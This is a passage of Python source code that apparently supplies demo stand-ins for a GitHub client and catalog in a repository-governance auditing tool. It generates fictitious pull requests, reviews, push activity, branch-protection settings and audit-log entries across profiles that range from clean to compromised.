        return {"id": int(hashlib.sha1(self.b.repo.encode()).hexdigest()[:7], 16), "name": self.b.repo,
                "full_name": f"{DEMO_ORG}/{self.b.repo}", "default_branch": "main", "size": 1024, "archived": False,
                "disabled": False, "fork": False, "visibility": "private", "html_url": self.url, "owner": {"login": DEMO_ORG}}

    def _pr_node(self, p: dict) -> dict:
        state = {"completed": "MERGED", "abandoned": "CLOSED"}.get(p.get("status") or "", "OPEN")
        author = _gh_login(p.get("createdBy"))
        created = _parse_iso(p["creationDate"])
        closed = _parse_iso(p["closedDate"]) if p.get("closedDate") else None
        reviews, requests = [], []
        for r in p.get("reviewers") or []:
            login, vote = _gh_login(r), int(r.get("vote") or 0)
            if not login or login == author:  # GitHub does not let authors review their own pull requests
                continue
            when = (closed or created + timedelta(hours=2)) - timedelta(minutes=30)
            if vote == 0:
                requests.append({"requestedReviewer": {"login": login}})
            else:
                reviews.append({"author": {"login": login}, "submittedAt": _iso(when),
                                "state": "APPROVED" if vote >= 5 else "CHANGES_REQUESTED" if vote <= -10 else "COMMENTED"})
        return {
            "number": p["pullRequestId"], "title": p.get("title") or "", "body": p.get("description") or "", "state": state,
            "isDraft": False, "url": f"{self.url}/pull/{p['pullRequestId']}", "createdAt": p["creationDate"],
            "updatedAt": p.get("closedDate") or p["creationDate"], "closedAt": p.get("closedDate"),
            "mergedAt": p.get("closedDate") if state == "MERGED" else None,
            "author": {"login": author} if author else None,
            "mergedBy": _gh_actor(p.get("closedBy")) if state == "MERGED" else None,
            "headRefName": (p.get("sourceRefName") or "").removeprefix("refs/heads/"),
            "baseRefName": (p.get("targetRefName") or "").removeprefix("refs/heads/"),
            "headRefOid": (p.get("lastMergeSourceCommit") or {}).get("commitId"),
            "baseRefOid": (p.get("lastMergeTargetCommit") or {}).get("commitId"),
            "mergeCommit": {"oid": p["lastMergeCommit"]["commitId"]} if p.get("lastMergeCommit") else None,
            "reviews": {"nodes": reviews}, "reviewRequests": {"nodes": requests},
        }

    def pull_requests(self, limit: int, since=None, page: int = 50) -> list[dict]:
        return [self._pr_node(p) for p in sorted(self.b.prs, key=lambda p: -p["pullRequestId"])][:limit]

    def pull_request_comments(self, numbers: list[int], batch: int = 10) -> dict[int, dict]:
        out = {}
        for n in numbers:
            plain, threads = [], []
            for t in self.b.threads.get(n, []):
                nodes = [{"databaseId": t["id"] * 100 + c["id"], "body": c["content"], "createdAt": c["publishedDate"],
                          "author": _gh_actor(c["author"]), "url": ""} for c in t["comments"]]
                path = ((t.get("threadContext") or {}).get("filePath") or "").lstrip("/")
                for node in nodes:
                    node["url"] = f"{self.url}/pull/{n}#" + (f"discussion_r{node['databaseId']}" if path else f"issuecomment-{node['databaseId']}")
                if path:
                    threads.append({"path": path, "comments": {"nodes": nodes}})
                else:
                    plain += nodes
            out[n] = {"comments": {"nodes": plain}, "reviews": {"nodes": []}, "reviewThreads": {"nodes": threads}}
        return out

    def activity(self, limit: int, since=None) -> list[dict]:
        out = []
        for push in self.b.pushes:
            for i, ru in enumerate(push["refUpdates"]):
                old, new = ru["oldObjectId"], ru["newObjectId"]
                kind = ("branch_creation" if old == ZERO_SHA else "branch_deletion" if new == ZERO_SHA
                        else "pr_merge" if new in self.merges else "push")
                out.append({"id": push["pushId"] * 10 + i, "before": old, "after": new, "ref": ru["name"], "timestamp": push["date"],
                            "activity_type": kind, "actor": _gh_actor(push["pushedBy"])})
        return sorted(out, key=lambda a: a["timestamp"], reverse=True)[:limit]

    def _strict(self) -> bool:
        return self.b.profile in _STRICT_POLICIES

    def branch(self, branch: str) -> dict:
        return {"name": branch, "protected": True, "protection": {"enabled": True}}

    def branch_protection(self, branch: str) -> dict | None:
        profile = self.b.profile
        if profile == "compromised":
            return {"required_pull_request_reviews": {"required_approving_review_count": 1, "dismiss_stale_reviews": False,
                                                      "require_last_push_approval": False},
                    "enforce_admins": {"enabled": False}, "allow_force_pushes": {"enabled": True}}
        if not self._strict():
            return {"required_pull_request_reviews": {"required_approving_review_count": 1, "dismiss_stale_reviews": True,
                                                      "require_last_push_approval": True},
                    "required_status_checks": {"strict": True, "contexts": ["ci/build"]},
                    "enforce_admins": {"enabled": False}, "allow_force_pushes": {"enabled": False}}
        return {"required_pull_request_reviews": {"required_approving_review_count": 2, "dismiss_stale_reviews": True,
                                                  "require_last_push_approval": True, "require_code_owner_reviews": True},
                "required_status_checks": {"strict": True, "contexts": ["ci/build", "ci/test"]},
                "required_conversation_resolution": {"enabled": True},
                "enforce_admins": {"enabled": True}, "allow_force_pushes": {"enabled": False}}

    def branch_rules(self, branch: str) -> list[dict]:
        if not self._strict():
            return []
        src = {"ruleset_source_type": "Organization", "ruleset_source": DEMO_ORG, "ruleset_id": 7}
        return [{"type": "required_signatures", **src}, {"type": "non_fast_forward", **src}]

    def audit_log(self, limit: int = 3000, since=None, until=None) -> list[dict]:
        now, full = self.b.now, f"{DEMO_ORG}/{self.b.repo}"
        created = {"@timestamp": _ms(now - timedelta(days=self.b.weeks * 7 + 8)), "action": "repo.create",
                   "actor": GITHUB_LOGINS["priya"], "repo": full, "visibility": "private"}
        entries = []
        if self.b.profile == "compromised":
            bypassed = next((p for p in self.b.prs if (p.get("completionOptions") or {}).get("bypassPolicy")), None)
            if bypassed:
                entries.append({"@timestamp": _ms(_parse_iso(bypassed["closedDate"]) + timedelta(seconds=5)),
                                "action": "protected_branch.policy_override", "actor": _gh_login(bypassed.get("closedBy")),
                                "repo": full, "branch": "main", "reason": "Release deadline"})
            entries.append({"@timestamp": _ms(now - timedelta(days=90)), "action": "protected_branch.update_required_approving_review_count",
                            "actor": GITHUB_LOGINS["marco"], "repo": full, "branch": "main"})
        elif self.b.profile == "moderate":
            entries.append({"@timestamp": _ms(now - timedelta(days=40)), "action": "protected_branch.update_required_approving_review_count",
                            "actor": GITHUB_LOGINS["marco"], "repo": full, "branch": "main"})
        return (entries + [created])[:limit]

    def commit_changes(self, sha: str) -> list[str]:
        return self.b.extra_changes.get(sha, [])

    def close(self) -> None:
        pass


class DemoGitHubCatalog:
    """Stands in for ``GitHubCatalog`` for the fictitious demo organization."""

    def owners(self) -> list[dict]:
        return [{"name": DEMO_ORG, "kind": "org", "label": DEMO_ORG}]

    def repositories(self, owner: str, viewer: str | None = None) -> list[dict]:
        from ddf_paw.github import _repo_row

        if owner.lower() != DEMO_ORG:
            return []
        sizes = {"compromised": 4_700, "moderate": 2_152, "fair": 1_690, "hygiene": 998, "clean": 787}
        created = "2026-01-12T09:00:00Z"
        rows = []
        for e in DEMO_CATALOG:
            for name, profile in e["repos"]:
                archived = name == "billing-v1"
                rows.append(_repo_row({
                    "id": int(hashlib.sha1(name.encode()).hexdigest()[:7], 16), "name": name, "owner": {"login": DEMO_ORG},
                    "default_branch": "main", "size": sizes.get(profile or "", 3_000 if archived else 0),
                    "archived": archived, "disabled": archived, "fork": False, "private": True, "visibility": "private",
                    "description": e["description"], "html_url": f"https://github.com/{DEMO_ORG}/{name}",
                    "created_at": created, "pushed_at": "2026-11-20T10:00:00Z" if profile or archived else created,
                }))
        return sorted(rows, key=lambda r: r["name"].lower())

    def close(self) -> None:
        pass


def cleanup_demo(path: Path) -> None:
    def retry(func, p, _exc):
        try:
            os.chmod(p, 0o700)
            func(p)
        except OSError:
            pass

    shutil.rmtree(path, onerror=retry)
